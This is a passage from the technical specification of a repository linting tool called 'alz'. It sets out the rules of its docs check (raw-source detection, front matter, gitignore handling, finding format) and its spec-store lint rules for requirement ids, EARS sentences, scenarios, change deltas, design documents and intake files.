  with its reason.

**History ids.** A template is `<prefix><n>`: a prefix of 1 to 32 characters, each an ASCII letter,
digit, `-`, `_`, `.`, `#` or `/`, then the placeholder `<n>` once, at the end. `T-<n>` and
`PROJ-<n>` are templates; `<n>`, `T-<n>-<n>`, `T-\d+` and a prefix with a space are not. Matching
takes time linear in the length of the line for each template, and no regular expression is
built from repository text, so no text in the repository can make the check slow.

**Pointers, not narration.** A doc points to the decision or story it serves with its front matter
`ref`, one id (below), which the line rules do not read. In the body a line may name an id of any
family that is not a history id: `See decision-12` passes unless `decision-<n>` is a template. A
line that names a task by a history id fails whatever its words, so narration is found without
judging what a sentence means.

**Evidence folders.** DOC105 reports a folder among the root entries, or at any depth in a doc
folder, whose name is `evidence`, `audit`, `audits`, `audit-trail`, `history`, `archive`,
`archived` or `review-evidence`, ignoring ASCII case. The finding is on the folder; the files in
it are still read by the other rules.

**Raw sources.** DOC106 reports a regular file among the root files or in a doc folder that is a
raw source by its name or by its first bytes, and names the kind it found (`PDF`, `image`,
`audio or video`, `office file`, `archive`, `transcript or mail`):
- by name: the extension, ignoring ASCII case, is one of `pdf`; `doc`, `docx`, `odt`, `rtf`,
  `pages`, `epub`, `ppt`, `pptx`, `odp`, `key`, `xls`, `xlsx`, `ods`, `numbers`; `png`, `jpg`,
  `jpeg`, `gif`, `webp`, `bmp`, `tif`, `tiff`, `heic`, `heif`, `avif`; `mp3`, `m4a`, `wav`,
  `ogg`, `oga`, `opus`, `flac`, `aac`, `mp4`, `m4v`, `mov`, `avi`, `mkv`, `webm`; `vtt`, `srt`,
  `eml`, `msg`, `mbox`; `zip`, `7z`, `rar`, `tar`, `gz`, `tgz`;
- by content, from at most the first 16 bytes of a file that is not a doc: `%PDF-`; the PNG
  signature `89 50 4E 47 0D 0A 1A 0A`; `FF D8 FF` (JPEG); `GIF87a` or `GIF89a`; `49 49 2A 00` or
  `4D 4D 00 2A` (TIFF); `RIFF` (WebP, WAV, AVI); `ftyp` at byte 4 (MP4, MOV, M4A, HEIC, AVIF);
  `OggS`; `fLaC`; `ID3` (MP3); `PK 03 04` (ZIP and the Office and OpenDocument formats);
  `D0 CF 11 E0 A1 B1 1A E1` (older Office files and Outlook messages); `1F 8B` (gzip);
  `37 7A BC AF 27 1C` (7z); `Rar!` and then `1A 07`.

SVG, plain text, CSV, JSON and HTML are not raw sources. A raster diagram is one, unless an `allow`
entry covers it with a reason.

**Front matter.** A doc in a doc folder (a root file needs none) starts with a front matter block:
its first line, after an optional UTF-8 byte order mark, is `---`, and the block ends at the next
line that is `---` or `...`; trailing spaces are allowed on both. A doc without one is DOC107 at
line 1. A block that is not closed, does not parse with the limits of §7.13 "YAML limits", is not
a mapping or holds a duplicate key is DOC108 at line 1. Then:
- `created` and `last-reviewed` are dates written `YYYY-MM-DD` that name a real day of the
  Gregorian calendar, taken from the scalar as written, quoted or not, and never read as a YAML
  timestamp. `last-reviewed` is not before `created`.
- `owner` is a role, `^[a-z][a-z0-9-]{0,63}$` (`architect`, `backend-engineer`), or a board
  handle, `@` and then 1 to 39 ASCII letters, digits, `-` or `_` (`@payments-team`). A name with a
  space and an email address are neither, so the owner is never a person's name or address.
- `ref` is optional: one id of 1 to 64 characters, each an ASCII letter, digit, `-`, `_`, `.`,
  `#` or `/` (`decision-12`, `T-42`). A list is DOC108.
- each key of `docs.front_matter` is a scalar that is not empty once white space is trimmed.

A required key that is missing or null is DOC108 at line 1, naming the key; an invalid value is
DOC108 at the line of its key. Other keys are allowed and not checked. The findings of one doc
come in the order `created`, `last-reviewed`, `owner`, `ref`, then `docs.front_matter`, and name
only keys the spec or `docs.front_matter` defines, never a value.

**The sources folder.** Raw sources (chat exports, PDFs, call recordings) stay on disk in the
sources folder and out of git; only the folder's manifest and checksums file, which the personal
layer's distill-sources skill writes, are committed. DOC201 and DOC202 run in both roles when the
sources folder exists; a missing one is no finding, and one that is not a folder is DOC201 on it.
- *Ignored* is decided by alz itself from the repository's own `.gitignore` files: the one in the
  root and the one in each folder down to the path, the sources folder and its subfolders
  included, read with the rules of gitignore(5) (`#` comments, `!` negation, a trailing `/` for
  folders, a leading or middle `/` that anchors a pattern to its file's folder, `*`, `?`,
  `[...]`, `**`, `\` escapes, and no re-inclusion of a path whose parent folder is ignored),
  matched case-sensitively. `.git/info/exclude`, `core.excludesFile` and the user's global ignore
  file are not read: the rule is about what the repository commits, so it gives the same answer on
  every machine and for every person, and no configuration of the repository takes part. Matching
  never backtracks: one path against one pattern takes time bounded by their lengths multiplied.
- *Tracked* is asked of git, in one call, `git -c core.fsmonitor=false --literal-pathspecs ls-files
  -z -- <sources folder>`, run in the repository root through the git runner with the environment
  of §9.4's identity calls (§6 "Git subprocesses": no shell, no terminal, the 2 minute deadline);
  `core.fsmonitor` is off as §9.4 requires of every call that reads the index. Its output is read
  as paths separated by NUL. Outside a git repository, as `git rev-parse --git-dir` tells it (§9.4),
  nothing is tracked. When git is missing or fails, tracking cannot be told: the error `docs` at the
  sources folder, `cannot tell which files git tracks`, and exit 1.
- DOC201 reports each file at any depth in the sources folder, other than the manifest and the
  checksums file directly in it and the `.gitignore` files in it, that is tracked or not ignored.
  It also reports the sources folder itself when a new file directly in it, named
  `alz-new-source.pdf`, would not be ignored.
- DOC202 reports the manifest, the checksums file and each `.gitignore` file in the sources folder
  that is ignored. A missing manifest or checksums file is no finding.

**Read limits.** A doc and a `.gitignore` file are read only when they are regular files of at most
1048576 bytes, through a handle opened without following a link. A larger one is DOC902 and is
not read; one that is not valid UTF-8 is DOC903. A `.gitignore` line longer than 4096 bytes is
DOC902 at its line. A `.gitignore` file that is not read leaves DOC201 and DOC202 undecided for the
paths under its folder, and its own finding fails the check. For DOC106 alz reads at most the first
16 bytes of any other file, so a large raw source costs nothing to find. A doc's lines have no limit
of their own: every rule reads a line in linear time, and no finding prints a line.

**Findings.** Each finding is a diagnostic of §10.1 with the code `docs`, which is in the table of
§10.1 (built, TASK-180.3): `error [docs] <path>:<line>: <rule> <message>` for a line, and
`error [docs] <path>: <rule> <message>` for a whole file or a folder, whose path ends in `/`.
`<path>` is the path from the repository root with `/` between segments on every platform,
stripped (class 1). Findings are sorted by path (the bytes of the printed path), then line (none
first), then rule id, then the text of the message, each (path, line, rule, message) at most once,
so two runs on the same files print the same bytes, whatever the order the walk found the entries
in. The problems of one front matter that share a line print in the order the keys are checked
(`created`, `last-reviewed`, `owner`, `ref`, then `docs.front_matter`), which is the order of
their messages for the required keys. A finding prints no text of a doc or a `.gitignore` file. The messages are part of
the contract only where the table or this section quotes them.

**What the check does when the rules are silent** (TASK-180.3).
- A file or folder in scope that the operating system will not let alz open or list is DOC904,
  `error [docs] <path>: DOC904 cannot be read`, which no `allow` entry keeps back (one that lists it
  keeps nothing back, so it is the warning of "The allow-list"); it counts as a finding, and the
  check goes on with the rest. A repository root that cannot be listed stops the check with the
  error `docs` and the failure, since nothing can be said about the docs. A file that is no regular file (a pipe, a socket,
  a device) is never opened and is no finding.
- A listed folder that is a link, or lies under one, is DOC901 on the first link, as is every link
  among the root entries; the check does not enter it. A root entry is read as such even when it is
  also a listed folder. Each folder of the manifest's list is reached from the root one segment
  at a time without following a link, the first one too, so a folder that cannot be opened (DOC904)
  or that became a link after the root was listed (DOC901) is reported at the segment, and not
  passed. A folder found below one is opened from a folder the check still holds open, or else
  from the root as below; a folder the check holds open is not checked again if another process
  moves or replaces it during the check, which a cloned repository alone cannot do. A folder the
  walk itself listed that then opens as no folder is DOC904, and one that is gone is no finding;
  a listed folder of the manifest that is missing or no folder is no finding either. The check
  holds at most three folders open at a time (the one it lists, the one above it and the one it
  listed before), however deep the tree is, and what it remembers of the folders still to be
  listed grows with their number and not with their depth: a sibling opens with one `openat`
  from the folder above it when that is open, and otherwise the folder above is opened again
  from the root, one segment at a time, with `O_NOFOLLOW` and `O_DIRECTORY` on each. A name that
  is empty, `.`, `..` or holds `/` or NUL is never opened.
- A path is left out (above) by comparing the path itself: `.git` byte for byte, a path of
  `layer.lock` as written, and a `docs.ignore` glob with the case folding of §4.3. The walk does not
  list below a folder that is left out, which is how everything under it is left out. DOC101 is
  never left out by `docs.ignore`, which only the rules DOC102 to DOC108 and DOC901 to DOC904 respect.
- A name that is not valid Unicode is shown with U+FFFD for each invalid byte and is read like any
  other; two such names that show the same are one finding.
- The `<n>` of "docs check passed" counts the docs read as text, so a doc that was too large or not
  UTF-8 is in no count.
- The same finding on two entries is printed once; two entries that print the same path keep each
  distinct message.
- A file directly in the root whose name starts with `.` and that is no doc (`.env`, `.npmrc`) is
  never opened: its first bytes tell DOC106 nothing and it may hold a secret. Its name alone
  decides, so `.env.pdf` is still a raw source by name.
- A rule that does not run in the role of the run (DOC201 and DOC202 for `repo`, every rule for a
  `hub` until TASK-180.4) cannot find anything, so an `allow` entry that lists only such rules is
  no warning.
- A `.md` file whose name is only its extension (`.md`) is a doc; a file named only `.pdf` has no
  extension and is no raw source by name. A file in a doc folder whose name says it is a raw source is
  not opened. A `RIFF` file is an image when its form type (bytes 8 to 11) is `WEBP` and audio or
  video otherwise, and an `ftyp` file is an image when its brand (bytes 8 to 11) is `heic`,
  `heix`, `mif1`, `msf1`, `avif` or `avis` and video or audio otherwise; a ZIP signature is
  named an archive.

**The allow-list.** A finding is not reported when an `allow` entry lists its rule and the
entry's path is the finding's path or a folder above it, compared after the case folding of §4.3.
An entry that keeps no finding back in a run, and lists at least one rule that runs in this role,
is the warning `docs` at `layer.yaml`,
`docs.allow[<n>] matches no finding; remove it`, which leaves the exit code alone. The reason is
for the people who review the manifest and is never printed. `docs.ignore` and `allow` live only
in the repository's own manifest (§5.2), next to the paths they name, where a change to either
shows in the same review as the docs.

**Windows.** Findings print paths with `/`, and a docs path in the manifest may use `\` (§5.2).
Every reparse point is a link (§9.1 "Links on Windows") and DOC901. Names, extensions, phrases and
templates are compared ignoring ASCII case on every platform, so a case-insensitive file system and
Linux give the same findings; a carriage return before a line feed is dropped. `.gitignore`
patterns are matched case-sensitively, as git matches them on Linux and in CI, so a pattern that
ignores a path only because macOS or Windows fold case does not count.

**Limits.** The check does not find a task named in words without an id or by an id family that is
not a template; a board in a folder with another name whose configuration is inside it (Backlog.md's
`--backlog-dir` with the folder configuration); a chat export saved as plain text, CSV, JSON or
HTML; docs outside the root files and the doc folders; setext headings; or a raw source in git's
history. It guards against drift by people and agents who follow the rules, and is not a security
boundary: whoever can change the docs can change `docs` in `layer.yaml`, and the review of the
change sees both.

### 9.6 Spec rules (lint and archive built; trace and contract planned)

`alz spec lint` is built (TASK-185.2, TASK-185.15; decision-57, decision-58, decision-59): the
layout, the grammars, the lint rules SPEC1xx, the read limits SPEC9xx and the findings below, the
design files and their rules of decision-59 included (`design.md`, the living `architecture.md`,
SPEC136, SPEC170 to SPEC175 and SPEC180 to SPEC185). The workflow section (§7.15) is built
(TASK-185.6, TASK-185.14), except its hooks and gate records (TASK-185.7, TASK-185.9). `alz spec
archive` is built (TASK-185.3.1, TASK-185.3.2; decision-60). `alz spec trace` and the contract
check are planned (TASK-185.4, TASK-185.5); where a paragraph describes them, nothing of it is
built. A product's behaviour is written down as
requirements in a *spec store*: one living capability spec per bounded context, changed only
through *change folders* whose ADDED, MODIFIED and REMOVED deltas merge into it when the change is
archived. Its architecture is written down the same way: a change's design document holds the
architecture deltas that merge into one living architecture per context. The personal layer's
gr-spec skill and its companions (spec-from-sources, contract-from-spec, plan-from-spec and
spec-verify) define the method and the formats; this section fixes the parts alz reads and checks,
so that alz, the skills and every hub cite the same names and rule ids. `alz spec lint` checks the
store (TASK-185.2), `alz spec trace` measures how a change is covered (TASK-185.4),
`alz spec archive` merges a change into the living specs and the living architecture (TASK-185.3.1,
TASK-185.3.2),
and the contract check finds a breaking contract change that no delta asks for (TASK-185.5). The
gates they check and their thresholds come from the workflow section (§7.15). The commands are new
and change no layer format, generated file or lock, so they come in a minor release (TASK-185.12).

**The spec store.** The store is the folder `specs/` at the root of the repository that holds it:
the client hub (§4.4), because one spec spans several repositories, or the one repository of a
product without a hub. Every spec command reads only the repository it runs in, and nothing
outside it: where coverage spans repositories, each repository writes its own report and the hub
combines them ("Trace", "Contract"). A path a command is given, such as a `--report`, lies inside
the repository or is a usage error. The layout:

```
specs/
├── README.md                              the contexts and their prefixes
├── <context>/
│   ├── spec.md                            the living capability spec of the context
│   ├── architecture.md                    the living architecture of the context
│   ├── screens/<screen>.md                intake of one screen
│   ├── screens/png/<screen>--<state>.png  the screen's exported images
│   └── sources/<source-id>.md             intake of one document or discussion
├── scenarios/<context>/<name>.md          hidden acceptance scenarios
├── changes/<change-id>/                   an open change
│   ├── deltas.md                          required
│   ├── proposal.md                        absent in the fast lane
│   └── design.md                          required from the design gate on, except in the fast lane
└── archive/<yyyy-mm-dd>-<change-id>/      an archived change, with the same files
```

- `<context>`, `<screen>`, `<state>`, `<name>` and `<change-id>` are kebab-case names: 1 to 64
  characters, lower-case ASCII letters and digits in groups joined by a single `-`, starting with a
  letter, which is `^[a-z][a-z0-9]*(-[a-z0-9]+)*$`. So the `--` of an image name always separates
  the screen from the state. `scenarios`, `changes` and `archive` are not context names.
- `<source-id>` is the id that the hub's sources manifest gives a raw source (§9.5 "The sources
  folder"): 1 to 64 characters, each an ASCII letter, digit, `-`, `_` or `.`, the first a letter or a
  digit (`S-4`).
- `<yyyy-mm-dd>` names a real day of the Gregorian calendar.
- Any other entry of the store is SPEC102, except a file named `.gitkeep`, which is ignored. Images
  are listed by name and never opened. Raw sources never enter the store: they stay in the ignored
  sources folder that §9.5 checks, and intake files cite them by their source id.

**Untrusted content.** Every file of the store is repository content: whoever can open a pull
request can write it, and a document or discussion quoted in an intake file can hold text written to
steer an agent. alz reads the store through the repository root (§4.3 "Links") without following a
link, and writes nothing there except through `alz spec archive` ("Archive", below). Every rule
reads a line in time linear in its length. The keywords, headings and table headers it looks for
are fixed texts of this section, compared as strings, and so are the prefixes it reads from
`specs/README.md`: no regular expression is built from repository text, so no text in the store can
make a command slow. A finding prints a path, a line number, a rule id, and ids and names that
passed the grammars of this section, never any other text of a file, so it cannot carry a source's
words to the agent that reads it.

**Hidden scenarios.** `specs/scenarios/` holds the acceptance scenarios that the verify gate runs and
that builders must never read, because agents optimise for the tests they can see (gr-spec §7).
Only the agents that `workflow.hidden_scenarios.readers` lists may read them, and the main session
only when `workflow.hidden_scenarios.main_session` is `true` (§7.15); the gr-spec skill gives that
role to the QA engineer, who writes them and runs the verify gate. By default no session and no
agent may, the owner's main session included: the hooks of TASK-185.7 deny the folder to every
session and agent that no layer lists.
The spec commands open `specs/scenarios/` only when given `--scenarios`: without it they neither
list nor read the folder and print nothing about it, so a builder's run of `alz spec lint` or
`alz spec trace` shows no scenario name. The verify gate and CI pass `--scenarios`. This keeps the
scenarios out of sight of agents that follow their instructions; it is not a security boundary
("Limits", below).

**The contexts.** A store holds `specs/README.md` with one table whose header is
`| Context | Prefix | Spec | Owner role |`. Each row names a context folder, the context's prefix
("Requirement ids", below), the text `<context>/spec.md` and a role, `^[a-z][a-z0-9-]{0,63}$`. A
context and a prefix each appear in one row. A missing file, table or cell, a context without its
folder and a folder without its row are SPEC101. The other lines of the README are for people.

**Markdown as alz reads it.** Lines end at a line feed, a carriage return before it is dropped, and
lines are counted from 1. A fenced code block (§9.5 "Lines") is skipped by every rule except the
marker rule. A heading is an ATX heading: up to three spaces, one to six `#`, then a space and its
text, without a closing `#` run and trailing white space. A table is a run of lines that start,
after up to three spaces, with `|`: its first line is the header, its second the delimiter row, and
the rest its rows; a line is split into cells at each `|` that does not follow a `\`, the empty
cells before the first `|` and after the last are dropped, and each cell is trimmed of white space.
A front matter block is read as §9.5 "Front matter" reads one, with the limits of §7.13 "YAML
limits".

**Requirement ids.** An id is `REQ-<PREFIX>-<number>`:
- `REQ-` in upper case;
- the prefix of its context: 2 to 10 characters, an upper-case ASCII letter and then upper-case
  ASCII letters or digits (`ORD`, `PAY2`);
- `-`, then the number, the whole run of digits after it: three digits for 1 to 999 (`001` to
  `999`), or four to nine digits without a leading `0` for 1000 and above. So each number has one
  spelling, and ids compare as bytes.

Ids are read where the formats define or name one: a requirement heading, the front matter key
`requirements` of an intake file, a Requirement cell of an intake table, the tag of a scenario and
the `Covers:` line of a hidden scenario, and an `Addresses:` line of a
`design.md` or an `architecture.md`. There a text that starts with `REQ-` and breaks the grammar
is SPEC110. In any other text, which only trace reads, an id is a match of the grammar whose `REQ-`
does not follow an ASCII letter, digit, `_` or `-` and whose number is not followed by an ASCII
letter, digit or `_`; a text that does not match is not an id. An id never changes and is never
reused: the *used* ids are those of every requirement heading in a living spec, in the deltas of an
open change, and in the deltas of an archived change, its REMOVED section included. Which number
comes next is not checked.

**Requirement blocks.** A requirement is a block: a level-3 heading `### <id> <title>`, with a
title that is not empty, and the lines after it up to the next heading of level 1 to 3. In a
`spec.md` the blocks stand under the level-2 heading `## Requirements`, and in a `deltas.md` under
`## ADDED`, `## MODIFIED` and `## REMOVED`. There a level-3 heading that does not start with an id
and a space is SPEC110. An id is defined once among the living specs (SPEC111), and its prefix is
that of the context whose `spec.md` holds it, or for a delta that of a context of `specs/README.md`
(SPEC113). A block holds, in this order:
- in MODIFIED and REMOVED only, as its first line that is not blank, `Based on: <commit>`: the
  commit of `spec.md` the delta was written against, as a full git object name of 40 or 64
  lower-case hexadecimal digits (SPEC132);
- except in REMOVED, the *sentence*: its first line that is not blank, joined with one space to the
  lines after it up to a blank line or a line that starts with `- ` or `Scenario:`;
- link lines, which start with `- `, such as `- Stories: …` and `- Contract: <operationId>, …`
  (trace reads the operation ids; lint checks only their Markdown links);
- scenarios (below): at least one in a living spec and in ADDED and MODIFIED (SPEC116);
- in MODIFIED a line `Was: <text>`, and in REMOVED a line `Reason: <text>`, each with text that is
  not empty (SPEC133).

**EARS.** A sentence takes one of the five shapes of the gr-spec skill's `references/ears.md`
(SPEC114):

| Shape | Form |
| --- | --- |
| Ubiquitous | `The <subject> shall <response>.` |
| Event-driven | `When <trigger>, the <subject> shall <response>.` |
| State-driven | `While <state>, the <subject> shall <response>.` |
| Optional feature | `Where <feature>, the <subject> shall <response>.` |
| Unwanted behaviour | `If <condition>, then the <subject> shall <response>.` |

The shapes While, When and If combine in that order, as in "While an order is open, when the
customer applies a voucher that has expired, the system shall keep the order total unchanged."
alz reads a sentence, with each run of white space as one space, in four steps:
1. It ends with `.` and holds the word `shall` exactly once (a word is a run of ASCII letters,
   compared as written). The response, the text between `shall ` and the final `.`, is not empty.
2. A sentence that starts with `The ` is ubiquitous: its subject is the text before ` shall `.
3. Any other sentence starts with `While `, `When `, `Where ` or `If `. Its *main clause* is the
   text after the last `, ` before ` shall `, and the text before the main clause is split into
   clauses where `, while `, `, when ` and `, if ` begin. Each clause has text after its keyword;
   the clauses follow the order While, When, If, each at most once; and a Where clause stands alone.
4. The main clause starts with `the `, or with `then the ` when the last clause is an If clause,
   which needs that `then `. The subject, the rest of the main clause, is not empty.

A sentence also holds none of the words the skill bans as unmeasurable (SPEC115), each compared
ignoring ASCII case where the characters next to it are not ASCII letters or digits: `fast`,
`quickly`, `user-friendly`, `appropriate`, `etc.`, `as needed` and `and/or`. Whether the subject is
the system and not the user, whether the response asks for one behaviour, and whether a value is
concrete are for the spec-review agent; alz does not judge meaning.

**Scenarios.** A scenario starts at a line of a requirement block that starts with `Scenario:`, and
its steps are the lines after it up to the first blank line, the next line that starts with
`Scenario:` or the end of the block, so a line belongs to one scenario at most. It is well
formed (SPEC117) when its name, the text after `Scenario:` without a trailing tag, is not empty;
each step starts, after white space, with `Given `, `When `, `Then ` or `And `; it has at least one
Given, exactly one When and at least one Then, in that order, with each `And` continuing the Given
or the Then before it and never the When; and a tag `(<id>)` at the end of its first line names the
id of its own block.

**The clarification marker.** `[NEEDS CLARIFICATION: <question>; <register id>]` marks a question
only the owner can answer. Each occurrence of the text `NEEDS CLARIFICATION`, in upper case as
written, in a file of the store other than `specs/README.md`, fenced code included, is a marker. It
is well formed when it stands on one line as `[NEEDS CLARIFICATION: `, a question, `; `, a register
id and `]`, where the `]` is the first one after the marker, the register id is the text between
the last `; ` before that `]` and the `]`, and the question has a character that is not white
space. A register id is 1 to 64 characters, each an ASCII letter, digit, `-`, `_`, `.`, `#` or `/`
(`Q-12`). A marker that is not well formed, such as one without a register id or one that a line
break splits, is SPEC120. A well-formed marker is *open*: lint counts the open markers of each file
in its summary, and at the spec gate an open marker in the change's folder is SPEC121 ("Gates").

**Deltas.** A change folder holds `deltas.md` (SPEC135). Its first heading is
`# <change-id> deltas`, with the folder's name; its other headings of level 1 and 2 are
`## ADDED`, `## MODIFIED` and `## REMOVED`, each at most once and in this order; a section holds
only requirement blocks and blank lines; and the file holds at least one block (SPEC130). Between
its first heading and its first section it holds only blank lines and, in a change without
`proposal.md`, at most one `Board:` line with the grammar of the one in `proposal.md` below, which names the
change's parent task on the fast lane ("Design"). Any other text there is
SPEC130, and so is a `Board:` line in the `deltas.md` of a change that has `proposal.md`, because a
change names its task in one place. Then:
- an ADDED id is not used yet (SPEC112): not in a living spec, not in an archived change and not in
  another open change;
- a MODIFIED or REMOVED id is a requirement of the living spec of its context (SPEC131);
- an id appears in one change at most once (SPEC134).

A `proposal.md`, when the folder has one, starts with the heading `# <change-id> <title>` and holds
a line that starts with `Board: ` and the id of the change's parent task on the board: the text up
to the first `. ` or the end of the line, without a final `.`, of 1 to 64 characters, each an ASCII
letter, digit, `-` or `.` (SPEC135). The contexts a change touches are those of the prefixes that
its deltas name. A `design.md` follows "Design", below. An archived change keeps
its files, and lint reads it only for its used ids.

**Design.** (Decision-59.) `design.md` is the change's architecture design
document: the architect writes it after the spec gate, and the design gate reviews it (§7.15
"Gates"). A change is on the *fast lane* (gr-spec §6) when its folder has no `proposal.md` and its
`deltas.md` holds exactly one requirement block, under `## ADDED` or `## MODIFIED`, and names the
change's parent task in a `Board:` line ("Deltas", above). From the spec gate on, a change without
`proposal.md` that breaks this is SPEC136, and it is not on the fast lane: it needs `design.md` like
any other, so leaving out `proposal.md` cannot take a larger change, or a removal, past the design
gate. A change that is not on the fast lane needs `design.md` from the design gate on (SPEC170). A
change on the fast lane may record the design gate as not applicable, with a reason that the owner
approves where the gate needs the owner (§7.15 "Gate records"), and its `design.md`, when it has one, is checked like any other.

A `design.md` holds two kinds of text. Sections of prose explain this change only, such as the
options considered, the migration steps, the risks and the test strategy; they stay in the change
folder and move with it to the archive. *Architecture deltas* are its lasting parts: element blocks
("Elements", below) under the headings `## Architecture ADDED`, `## Architecture MODIFIED` and
`## Architecture REMOVED`, which archive merges into the living architecture of each context ("The
living architecture", below). A change that adds requirements without changing the architecture
has no architecture section. The grammar of `design.md` (SPEC171):
- its first heading is `# <change-id> design`, with the folder's name;
- each of the three architecture headings appears at most once, and they come in this order; any
  other level-2 heading starts a section of prose, except that a level-2 heading whose text starts
  with `Architecture`, compared without regard to ASCII case, and is none of the three is SPEC171, so
  a misspelt section is never left out of the merge;
- an architecture section runs to the next heading of level 1 or 2 and holds only element blocks
  and blank lines, and outside those sections no level-3 heading starts with `ARC-`;
- every fenced code block closes before the end of the file, so that no fence hides a later
  heading; a fence that an element block opens must close inside that block, or it is SPEC180
  ("Elements");
- an `Addresses:` line outside an element block is not empty.

An *`Addresses:` line* is a line outside fenced code that starts with `Addresses:`. The text after
`Addresses:`, trimmed of white space, lists requirement ids separated by `, `; a line with no text
there is *empty*, and a position that is not an id is SPEC110, as in a `Covers:` line. Only these
lines cite requirements: an id in prose is not a citation. A *prose* `Addresses:` line stands outside
the element blocks of `design.md`; an *element's* stands in an ADDED or MODIFIED element of
`design.md` or in an element of a living `architecture.md`. Then:
- a prose `Addresses:` line names only ADDED, MODIFIED and REMOVED requirements of the change
  (SPEC172);
- an element's `Addresses:` line names only requirements that a living spec defines or, in
  `design.md`, that the change adds, and none that the change removes, because the element outlives
  the change (SPEC175). So a modified element keeps its citations of requirements the change does
  not touch, and a new element may cite an existing requirement;
- from the design gate on, in a change that has `design.md`, each ADDED and MODIFIED requirement is
  named by at least one of its `Addresses:` lines, prose or element (SPEC173); the test strategy,
  which says which levels prove which requirements, usually names them all. A change on the fast
  lane without `design.md` has nothing for SPEC173 to check, and any other change without it is
  SPEC170 already;
- from the design gate on, no element of a living architecture addresses a requirement that the
  change removes, unless the change's `design.md` modifies or removes that element, so the archive
  never leaves an element that addresses a requirement that is gone (SPEC174).

**Elements.** (Decision-59.) An *element* is a lasting part of a context's
architecture: a component, a store and its data model, an event between contexts, a non-functional
target, or a decision that holds beyond the change, which links to its decision record. An element
need not address a requirement. An element id is `ARC-<PREFIX>-<number>`: `ARC-` in upper case, then
the prefix and the number as "Requirement ids" spells them. The prefix decides the element's
context: an element of a living `architecture.md` has the prefix of the context that holds it, and
an element delta belongs to the context whose prefix its id has, which is a context of
`specs/README.md` (SPEC183). An element id never changes and is never reused: the *used* element ids
are those of every element heading in a living architecture, in the `design.md` of an open change
and in the `design.md` of an archived change, its REMOVED section included. An element is a block: a
level-3 heading `### <element id> <title>`, with a title that is not empty, and the lines after it up
to the next heading of level 1 to 3, so it may hold lists, tables, headings of level 4 to 6 and
fenced code such as a diagram. Outside fenced code a block holds (SPEC180):
- in MODIFIED and REMOVED, as its first line that is not blank, one `Based on: <commit>`: the commit
  of the context's `architecture.md` that the delta was written against, as a full git object name of
  40 or 64 lower-case hexadecimal digits;
- in ADDED, in MODIFIED and in a living `architecture.md`, its text: at least one line that is not
  blank and is none of the lines this list names, and any number of `Addresses:` lines, none empty;
- in MODIFIED exactly one line `Was: <text>`, and in REMOVED exactly one line `Reason: <text>`, each
  with text that is not empty.

A REMOVED block holds nothing else but blank lines. A `Based on:`, `Was:` or `Reason:` line where the
list puts none, such as a second `Based on:` line, is SPEC180. So is a heading that does not start
with an element id and a space, or has no title, and a fenced code block that opens in a block and
does not close inside that same block: before the next line that would be a heading of level 1 to 3
if it stood outside the fence, and before the end of the file. So no fence hides a later element. An
element id is defined once among the living architectures (SPEC181). An ADDED element id is not in a living
architecture, in the `design.md` of an archived change or in the `design.md` of another open change
(SPEC182). A MODIFIED or REMOVED element id is an element of the living architecture of its context
(SPEC184). An element id appears in one change at most once (SPEC185).

**The living architecture.** (Decision-59. Lint reads it; `alz spec archive` writes it; TASK-185.3.1, TASK-185.3.2.)
`specs/<context>/architecture.md` is the living architecture of a context: the elements that serve
its requirements as of the last archived change, so the architecture is current wherever the spec
is. It changes through the architecture deltas of a change, which `alz spec archive` merges
("Archive", below). A context needs no such file, and archive writes one when a change adds the
first element of a context that has none. Its element blocks stand under the level-2 heading
`## Elements`, up to the next heading of level 1 or 2. The file holds that heading at most once, and
a second one is SPEC180. There a level-3 heading that does not start with an element id and a space
is SPEC180, and its `Addresses:` lines follow SPEC175. Every fenced code block of the file closes
before its end (SPEC180). The rest of the file is prose for people, such as an overview or a diagram,
which archive leaves as it is and lint checks only for markers and links. A file without
`## Elements` has no elements and no finding of its own.

**Intake files.** spec-from-sources writes one intake file per screen and one per document or
discussion. Each starts with a front matter block (SPEC140):
- a screen, `<context>/screens/<screen>.md`: `screen`, `kind` (`design` or `product`), `source` and
  `purpose`, each text that is not empty, and `requirements`, a list of ids;
- a text source, `<context>/sources/<source-id>.md`: `source`, the file's `<source-id>`; `kind`
  (`document` or `discussion`); `title` and `covers`, each text that is not empty; and
  `requirements`, a list of ids.

Other keys are allowed and not read. The tables stand under these level-2 headings with exactly
these headers; a missing section, another header and a row with another number of cells are
SPEC141:

| File | Section | Header |
| --- | --- | --- |
| screen | `## Fields` | `Field (as shown) \| Meaning \| Type \| Unit / format \| Empty allowed \| Source \| Requirement` |
| screen | `## States` | `State \| Shown when \| Image \| Requirement` |
| screen | `## Actions and navigation` | `Action \| Result \| Requirement` |
| screen | `## Text keys` | `Key \| Text shown \| Notes (plural, variables, max length)` |
| text source | `## Candidate requirements` | `# \| As the source states it \| Cited at \| Status \| Requirement` |
| text source | `## Rules` | `Rule \| Cited at \| Status \| Requirement` |
| text source | `## Terms` | `Term \| Meaning as the source uses it \| Cited at` |

Each row is an *item*, and every item cites its source:
- a Fields row's Source cell is `API`, `computed by API`, `app` or `static`, and a text source's
  Cited at cell is not empty (SPEC142); a screen's items are cited by its front matter `source`;
- the Requirement cell of a Fields, States, Actions, Candidate requirements or Rules row is one id,
  the text `needs requirement`, or one well-formed marker (SPEC143);
- an id that a Requirement cell or a front matter `requirements` names is defined in a living spec
  or in the ADDED or MODIFIED section of an open change (SPEC144);
- a Status cell is `proposed`, `asked`, `assumed`, or `decided` followed by ` (`, who decided and
  where, and `)` (SPEC145);
- a States row's Image cell that ends in `.png` is `<screen>--<state>.png` for this screen and
  names a regular file in its `screens/png/` (SPEC147). Other Image cells, such as `— not drawn —`
  or a design-tool node id, are not checked.

**Hidden scenario files.** With `--scenarios`, each file of `specs/scenarios/<context>/` starts
with the heading `# <name>` and holds a line `Covers: <id>, <id>…` with at least one id, a line
that starts with `Runs against: ` and the sections `## Steps`, `## Expected` and `## Judge`
(SPEC160); its ids follow SPEC110 and SPEC144.

**Links.** An inline Markdown link `[text](<target>)` in a file of the store is checked when its
target starts neither with a scheme (ASCII letters, digits, `+`, `-` or `.`, then `:`) nor with
`#`. Read without its `#` fragment and relative to the file's folder, the target names a regular
file or a folder inside the repository, reached without a link and without leaving the repository
root (SPEC150). A target longer than 4096 bytes, or with a segment longer than 255 bytes, names nothing and is
SPEC150 without a lookup. The targets of a line are disjoint: a `](` that starts
inside the target of the link before it, or before the `>` that ends a `<...>` target, is part of
that target and starts no link of its own. No file outside `specs/scenarios/` links into it
(SPEC151); the folder is told as §4.3 tells names, and also when its first segment folds to `specs`
